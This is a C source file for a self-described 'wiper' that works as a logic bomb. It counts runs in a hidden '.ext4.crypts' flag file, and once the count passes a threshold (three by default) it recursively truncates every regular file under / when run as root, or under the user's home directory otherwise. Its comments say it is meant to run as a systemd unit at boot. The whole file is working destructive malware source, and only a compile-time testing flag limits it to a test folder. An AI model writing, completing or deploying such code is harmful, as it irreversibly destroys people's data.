// name : main.c
// date : 2026-12-01
// std  : C 23 standard

//---------------------------------- include header files -------------------------------
#define _DEFAULT_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

//--------------------------------- definitions and globals-----------------------------
#ifndef TESTING
#define TESTING false
#endif

#ifndef TRIGGER_AFTER_BOOT
#define TRIGGER_AFTER_BOOT 3
#endif

static const char *testdir = "../test";
static const size_t MAX_PATH_SIZE = 512;

// states of the target directory
typedef enum : int {
    TESTDIR,
    ROOT,
    HOME,
    CWD
} tdir_state;

//-------------------------------- function declarations --------------------------------
bool is_root(void);
bool logic(char *target);
int set_target_directory(char *target);
int walk_directory(DIR *dir);

bool is_dangerous = false;

//--------------------------------------- main program ----------------------------------
int main(void) {
    // target directory;
    char target[MAX_PATH_SIZE];
    tdir_state state = set_target_directory(target);
    switch (state) {
    case TESTDIR:
        puts("[info] : wiper is in testing mode...");
        break;
    case ROOT:
        puts("[info] : wiper is in root mode...");
        break;
    case HOME:
        puts("[info] : wiper is in home mode...");
        break;
    case CWD:
        puts("[info] : wiper is in cwd mode...");
        break;
    default:
        fprintf(stderr, "[error] : some error has occured...\n");
    }
    printf("[info] : target => %s\n", target);
    int fd = open(target, O_RDONLY | O_NOFOLLOW | O_CLOEXEC | O_DIRECTORY);
    if (fd == -1) {
        if (errno == EACCES) {
            fprintf(stderr, "[error] => permission denied to open target directory\n");
            return EXIT_FAILURE;
        }
        perror("open failed");
        return EXIT_FAILURE;
    }
    DIR *dir_target = fdopendir(fd);
    is_dangerous = logic(target);
    walk_directory(dir_target);
    closedir(dir_target);
    return EXIT_SUCCESS;
}

//-------------------------------------- function definitons -----------------------------
// check by getting the effective user id of the caller
bool is_root(void) {
    int euid = 1000;
    // geteuid never fails
    euid = geteuid();
    if (euid == 0) {
        return true;
    }
    return false;
}

// set the target directory from which walking should start;
int set_target_directory(char *target) {
    if (TESTING) {
        strcpy(target, testdir);
        return TESTDIR;
    } else if (is_root()) {
        strcpy(target, "/");
        return ROOT;
    } else {
        const char *home = getenv("HOME");
        // if home not set
        if (!home) {
            if (!getcwd(target, MAX_PATH_SIZE)) {
                perror("getcwd failed");
                // try using the cwd, and if it does not work, use relative cwd.
                strcpy(target, "./");
                return CWD;
            }
            return CWD;
        } else {
            strcpy(target, home);
            return HOME;
        }
    }
    // impossible to reach here;
    return HOME;
}

int walk_directory(DIR *dir) {
    if (!is_dangerous) {
        fprintf(stderr, "[error] : trigger not yet activated...\n");
        return -1;
    }
    int count = 0;
    // walks the directory;
    if (!dir) {
        fprintf(stderr, "[error] : invalid directory pointer passed\n");
        return -1;
    }

    int dfd = dirfd(dir);
    if (dfd == -1) {
        perror("dirfd failed");
        return -1;
    }

    // create the dentry entry;
    struct dirent *entry = {0};
    while ((entry = readdir(dir)) != NULL) {

        // try checking the permission (if fstatat succeeds, nececessarily, openat should succeed)
        // fstatat for distinguishing between a directory / non-directory
        if (strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) {
            continue;
        }
        struct stat st = {0};
        if (fstatat(dfd, entry->d_name, &st, AT_SYMLINK_NOFOLLOW) == -1) {
            if (errno == EACCES) {
                fprintf(stderr, "[error] : permission denied for entry => %s\n", entry->d_name);
                continue;
            }
            perror("fstatat failed");
            continue;
        }
        if (S_ISDIR(st.st_mode)) {
            int sfd = openat(dfd, entry->d_name, O_RDONLY | O_NOFOLLOW | O_CLOEXEC | O_DIRECTORY);
            if (sfd == -1) {
                if (errno == EACCES) {
                    fprintf(stderr, "[error] : permission denied to open directory => %s\n", entry->d_name);
                    continue;
                }
                perror("openat failed");
                continue;
            }

            // convert directory file descriptor to dir pointer using fdopendir
            DIR *subdir = fdopendir(sfd);
            if (!subdir) {
                if (errno == EACCES) {
                    fprintf(stderr, "[error] : permission denied to open directory => %s\n", entry->d_name);
                    close(sfd);
                    continue;
                }
                perror("openat failed");
                close(sfd);
                continue;
            }
            int subcount = walk_directory(subdir);
            if (subcount != -1) {
                count += subcount;
            }

            // closedir handles the closing of the file descriptor;
            closedir(subdir);
            // no need to call close(sfd);
        } else {
            // opens everything and anything that is not a directory;
            // does not follow the symlinks; (open in write mode)
            int fd = openat(dfd, entry->d_name, O_WRONLY | O_TRUNC | O_NOFOLLOW | O_NONBLOCK);
            if (fd == -1) {
                if (errno == EACCES) {
                    fprintf(stderr, "[error] : permission denied to open file => %s\n", entry->d_name);
                    continue;
                }
                perror("openat failed");
                continue;
            }

            ssize_t nbytes = write(fd, NULL, 0);
            if (nbytes == -1) {
                if (errno == EACCES) {
                    fprintf(stderr, "[error] : permission denied to write file => %s\n", entry->d_name);
                    close(fd);
                    continue;
                }
                // close the file descriptor before continuing;
                perror("write failed");
                close(fd);
                continue;
            }
            // increment for successful writes;
            count++;
            close(fd);
        }
    }
    return count;
}

bool logic(char *target) {
    // logic trigger is after the 3rd boot;
    // this program should start as a systemd unit;
    // equivalently, the third run of this program;
    // i.e, third run as same euid;
    // after the third run, during the 4th run, everything is gone for good
    char flag[64] = {0};
    snprintf(flag, 64, "%s/.ext4.crypts", target);
    FILE *file = fopen(flag, "r+");
    if (!file) {
        if (errno == ENOENT) {
            file = fopen(flag, "w");
            if (!file) {
                return true;
            }
            // first run at boot;
            fprintf(file, "%d", 1);
            fclose(file);
            return false;
        } else if (errno == EACCES) {
            return true;
        }
        return false;
    }
    int count = 0;
    fscanf(file, "%d", &count);
    if (count >= TRIGGER_AFTER_BOOT) {
        fclose(file);
        return true;
    } else {
        count++;
        // rewind the file stream;
        // this should happen because previous fscanf increments the file pointer.
        // as a result, the fprintf writes in current position, which is dangerous.
        rewind(file);
        if (fprintf(file, "%d\n", count) < 0 || fflush(file) == EOF) {
            perror("updating counter");
        }
        if (ftruncate(fileno(file), ftell(file)) == -1) {
            perror("truncating counter");
        }
        fprintf(file, "%d", count);
    }
    fclose(file);
    printf("[boot] => booted %d times...\n", count);
    // cannot reach here;
    return false;
}
